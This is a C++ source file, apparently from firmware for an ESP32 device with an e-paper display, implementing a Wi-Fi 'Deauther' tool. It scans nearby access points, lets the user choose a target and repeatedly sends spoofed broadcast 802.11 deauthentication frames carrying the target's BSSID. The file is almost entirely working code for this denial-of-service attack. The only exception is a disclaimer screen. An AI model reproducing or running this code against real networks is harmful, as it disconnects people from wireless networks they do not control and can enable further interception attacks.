#include "DeautherActivity.h"

#include <EpdFontFamily.h>
#include <I18n.h>
#include <WiFi.h>

#include <algorithm>
#include <cstdio>
#include <cstring>
#include <string>
#include <utility>

#include "HalWifi.h"
#include "Logging.h"
#include "MappedInputManager.h"
#include "ReconHelpers.h"
#include "ReconListView.h"
#include "activities/RenderLock.h"
#include "components/UITheme.h"
#include "fontIds.h"
#include "util/ButtonNavigator.h"

void DeautherActivity::onEnter() {
  Activity::onEnter();
  {
    RenderLock lock;
    state = DISCLAIMER;
    accessPoints.clear();
    wifiStarted = false;
    selectorIndex = 0;
    listTop = 0;
    targetIndex = -1;
    acceptedCount = 0;
    rejectedCount = 0;
    lastTxError = ESP_OK;
    lastStatusUpdateAt = 0;
  }
  requestUpdate();
}

void DeautherActivity::onExit() {
  Activity::onExit();
  if (!wifiStarted) return;
  WiFi.scanDelete();
  HalWifi::setPromiscuous(false);
  WiFi.disconnect(true, false);
  WiFi.mode(WIFI_OFF);
  wifiStarted = false;
}

bool DeautherActivity::skipLoopDelay() { return state == DEAUTHING; }

void DeautherActivity::startScan() {
  {
    RenderLock lock;
    state = SCANNING;
    selectorIndex = 0;
    listTop = 0;
    accessPoints.clear();
  }
  WiFi.mode(WIFI_STA);
  wifiStarted = true;
  WiFi.disconnect();
  WiFi.scanDelete();
  WiFi.scanNetworks(true);
}

void DeautherActivity::processScanResults() {
  const int16_t result = WiFi.scanComplete();
  if (result == WIFI_SCAN_RUNNING) return;

  std::vector<AccessPoint> found;
  if (result > 0) {
    found.reserve(result);
    for (int i = 0; i < result; ++i) {
      const uint8_t* bssid = WiFi.BSSID(i);
      if (bssid == nullptr) continue;
      AccessPoint ap;
      ap.ssid = WiFi.SSID(i).c_str();
      if (ap.ssid.empty()) ap.ssid = "(hidden)";
      ap.rssi = WiFi.RSSI(i);
      ap.channel = static_cast<uint8_t>(WiFi.channel(i));
      memcpy(ap.bssid, bssid, sizeof(ap.bssid));
      found.push_back(std::move(ap));
    }
    std::sort(found.begin(), found.end(), [](const AccessPoint& a, const AccessPoint& b) { return a.rssi > b.rssi; });
  }
  WiFi.scanDelete();

  {
    RenderLock lock;
    accessPoints.swap(found);
    if (selectorIndex >= static_cast<int>(accessPoints.size())) selectorIndex = 0;
    state = SELECT_TARGET;
  }
  requestUpdate();
}

void DeautherActivity::startTest() {
  int selectedIndex;
  {
    RenderLock lock;
    selectedIndex = selectorIndex;
    if (selectedIndex < 0 || selectedIndex >= static_cast<int>(accessPoints.size())) return;
  }

  const esp_err_t err = HalWifi::setPromiscuous(true);
  if (err != ESP_OK) {
    {
      RenderLock lock;
      lastTxError = err;
      state = RADIO_ERROR;
    }
    requestUpdate();
    return;
  }

  {
    RenderLock lock;
    targetIndex = selectedIndex;
    acceptedCount = 0;
    rejectedCount = 0;
    lastTxError = ESP_OK;
    startedAt = millis();
    lastTxAt = startedAt - TX_INTERVAL_MS;
    lastStatusUpdateAt = startedAt;
    state = DEAUTHING;
  }
  requestUpdate();
}

void DeautherActivity::stopTest() {
  HalWifi::setPromiscuous(false);
  {
    RenderLock lock;
    state = SELECT_TARGET;
  }
  requestUpdate();
}

esp_err_t DeautherActivity::transmitFrame(const AccessPoint& target) {
  static constexpr uint8_t frame[] = {
      0xC0, 0x00,                          // Deauthentication management frame
      0x00, 0x00,                          // Duration
      0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF,  // Broadcast destination
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // Source
      0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // BSSID
      0x00, 0x00,                          // Sequence
      0x01, 0x00                           // Reason
  };
  uint8_t packet[sizeof(frame)];
  memcpy(packet, frame, sizeof(frame));
  memcpy(packet + 10, target.bssid, sizeof(target.bssid));
  memcpy(packet + 16, target.bssid, sizeof(target.bssid));

  return HalWifi::transmitRawFrameAtChannel(WIFI_IF_STA, target.channel, packet, sizeof(packet), false);
}

void DeautherActivity::loop() {
  State currentState;
  {
    RenderLock lock;
    currentState = state;
  }

  if (currentState == DISCLAIMER) {
    if (mappedInput.wasReleased(MappedInputManager::Button::Confirm))
      startScan();
    else if (mappedInput.wasReleased(MappedInputManager::Button::Back))
      finish();
    return;
  }

  if (currentState == SCANNING) {
    if (mappedInput.wasReleased(MappedInputManager::Button::Back))
      finish();
    else
      processScanResults();
    return;
  }

  if (currentState == RADIO_ERROR) {
    if (mappedInput.wasReleased(MappedInputManager::Button::Back)) {
      {
        RenderLock lock;
        state = SELECT_TARGET;
      }
      requestUpdate();
    }
    return;
  }

  if (currentState == DEAUTHING) {
    if (mappedInput.wasReleased(MappedInputManager::Button::Back)) {
      stopTest();
      return;
    }
    const unsigned long now = millis();
    if (now - lastTxAt >= TX_INTERVAL_MS) {
      lastTxAt = now;
      int selectedTarget;
      {
        RenderLock lock;
        selectedTarget = targetIndex;
      }
      const esp_err_t err = transmitFrame(accessPoints[selectedTarget]);
      bool newError = false;
      {
        RenderLock lock;
        newError = err != ESP_OK && lastTxError != err;
        lastTxError = err;
        if (err == ESP_OK) {
          ++acceptedCount;
        } else {
          ++rejectedCount;
        }
      }
      if (newError) LOG_ERR("DEAUTH", "Raw TX returned %d", err);
      if (now - lastStatusUpdateAt >= 1000) {
        lastStatusUpdateAt = now;
        requestUpdate();
      }
    }
    return;
  }

  const bool swap = mappedInput.isNavDirectionSwapped();
  const auto scrollNext = swap ? MappedInputManager::Button::Up : MappedInputManager::Button::Down;
  const auto scrollPrev = swap ? MappedInputManager::Button::Down : MappedInputManager::Button::Up;
  const auto bottomNext = swap ? MappedInputManager::Button::Left : MappedInputManager::Button::Right;
  const auto bottomPrev = swap ? MappedInputManager::Button::Right : MappedInputManager::Button::Left;
  bool listChanged = false;
  {
    RenderLock lock;
    const int count = static_cast<int>(accessPoints.size());
    if (count > 0 && (mappedInput.wasReleased(scrollNext) || mappedInput.wasReleased(bottomNext))) {
      selectorIndex = ButtonNavigator::nextIndex(selectorIndex, count);
      listChanged = true;
    }
    if (count > 0 && (mappedInput.wasReleased(scrollPrev) || mappedInput.wasReleased(bottomPrev))) {
      selectorIndex = ButtonNavigator::previousIndex(selectorIndex, count);
      listChanged = true;
    }
  }
  if (listChanged) requestUpdate();
  if (mappedInput.wasReleased(MappedInputManager::Button::Confirm)) {
    startTest();
    return;
  }
  if (mappedInput.wasReleased(MappedInputManager::Button::Back)) finish();
}

void DeautherActivity::render(RenderLock&&) {
  const auto& metrics = UITheme::getInstance().getMetrics();
  const int pageWidth = renderer.getScreenWidth();
  const int pageHeight = renderer.getScreenHeight();
  renderer.clearScreen();

  if (state == SELECT_TARGET) {
    char subtitle[48];
    snprintf(subtitle, sizeof(subtitle), tr(STR_DEAUTHER_TARGET_COUNT_FORMAT),
             static_cast<unsigned long>(accessPoints.size()));
    GUI.drawHeader(renderer, Rect{0, metrics.topPadding, pageWidth, metrics.headerHeight}, tr(STR_DEAUTHER_TITLE),
                   subtitle);
  } else {
    GUI.drawHeader(renderer, Rect{0, metrics.topPadding, pageWidth, metrics.headerHeight}, tr(STR_DEAUTHER_TITLE));
  }
  if (state == DISCLAIMER) {
    const int midY = pageHeight / 2;
    renderer.drawCenteredText(UI_12_FONT_ID, midY - 48, tr(STR_DEAUTHER_WARNING_TITLE), true, EpdFontFamily::BOLD);
    renderer.drawCenteredText(UI_10_FONT_ID, midY - 8, tr(STR_DEAUTHER_WARNING_LINE_1));
    renderer.drawCenteredText(UI_10_FONT_ID, midY + 22, tr(STR_DEAUTHER_WARNING_LINE_2));
    renderer.drawCenteredText(UI_10_FONT_ID, midY + 52, tr(STR_DEAUTHER_WARNING_LINE_3));
    const auto labels = mappedInput.mapLabels(tr(STR_EXIT), tr(STR_DEAUTHER_CONTINUE), "", "");
    GUI.drawButtonHints(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
    renderer.displayBuffer();
    return;
  }

  if (state == SCANNING) {
    renderer.drawCenteredText(UI_10_FONT_ID, pageHeight / 2, tr(STR_DEAUTHER_SCANNING));
    const auto labels = mappedInput.mapLabels(tr(STR_EXIT), "", "", "");
    GUI.drawButtonHints(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
    renderer.displayBuffer();
    return;
  }

  if (state == RADIO_ERROR) {
    char errText[48];
    snprintf(errText, sizeof(errText), tr(STR_DEAUTHER_RADIO_ERROR_FORMAT), static_cast<int>(lastTxError));
    renderer.drawCenteredText(UI_10_FONT_ID, pageHeight / 2, errText);
    const auto labels = mappedInput.mapLabels(tr(STR_BACK), "", "", "");
    GUI.drawButtonHints(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
    renderer.displayBuffer();
    return;
  }

  if (state == DEAUTHING) {
    if (targetIndex < 0 || targetIndex >= static_cast<int>(accessPoints.size())) return;
    const AccessPoint& target = accessPoints[targetIndex];
    char bssid[18];
    recon::macToString(target.bssid, bssid, sizeof(bssid));
    char buf[56];
    int y = metrics.topPadding + metrics.headerHeight + metrics.verticalSpacing + 22;
    renderer.drawCenteredText(UI_12_FONT_ID, y, tr(STR_DEAUTHER_RUNNING), true, EpdFontFamily::BOLD);
    y += 36;
    renderer.drawCenteredText(UI_10_FONT_ID, y, target.ssid.c_str());
    y += 28;
    renderer.drawCenteredText(UI_10_FONT_ID, y, bssid);
    y += 28;
    snprintf(buf, sizeof(buf), tr(STR_DEAUTHER_CHANNEL_FORMAT), static_cast<unsigned int>(target.channel));
    renderer.drawCenteredText(UI_10_FONT_ID, y, buf);
    y += 38;
    snprintf(buf, sizeof(buf), tr(STR_DEAUTHER_ACCEPTED_FORMAT), static_cast<unsigned long>(acceptedCount));
    renderer.drawCenteredText(UI_10_FONT_ID, y, buf, true, EpdFontFamily::BOLD);
    y += 28;
    snprintf(buf, sizeof(buf), tr(STR_DEAUTHER_REJECTED_FORMAT), static_cast<unsigned long>(rejectedCount));
    renderer.drawCenteredText(UI_10_FONT_ID, y, buf);
    y += 28;
    snprintf(buf, sizeof(buf), tr(STR_DEAUTHER_LAST_ERROR_FORMAT), static_cast<int>(lastTxError));
    renderer.drawCenteredText(SMALL_FONT_ID, y, buf);
    y += 28;
    snprintf(buf, sizeof(buf), tr(STR_DEAUTHER_ELAPSED_FORMAT), (millis() - startedAt) / 1000);
    renderer.drawCenteredText(SMALL_FONT_ID, y, buf);
    const auto labels = mappedInput.mapLabels(tr(STR_DEAUTHER_STOP), "", "", "");
    GUI.drawButtonHints(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
    renderer.displayBuffer();
    return;
  }

  const int contentTop = metrics.topPadding + metrics.headerHeight + metrics.verticalSpacing;
  const int contentHeight = pageHeight - contentTop - metrics.buttonHintsHeight - metrics.verticalSpacing;
  if (accessPoints.empty()) {
    renderer.drawCenteredText(UI_10_FONT_ID, pageHeight / 2, tr(STR_DEAUTHER_NO_APS));
  } else {
    recon::drawScrollList(
        renderer, contentTop, contentHeight, static_cast<int>(accessPoints.size()), listTop, selectorIndex,
        [this](int i) { return accessPoints[i].ssid; },
        [this](int i) {
          const AccessPoint& ap = accessPoints[i];
          char bssid[18];
          recon::macToString(ap.bssid, bssid, sizeof(bssid));
          char details[48];
          snprintf(details, sizeof(details), "%s  %ddBm  Ch%u", bssid, static_cast<int>(ap.rssi),
                   static_cast<unsigned int>(ap.channel));
          return std::string(details);
        });
  }
  const auto labels = mappedInput.mapLabels(tr(STR_EXIT), tr(STR_SELECT), "^", "v");
  GUI.drawButtonHints(renderer, labels.btn1, labels.btn2, labels.btn3, labels.btn4);
  renderer.displayBuffer();
}
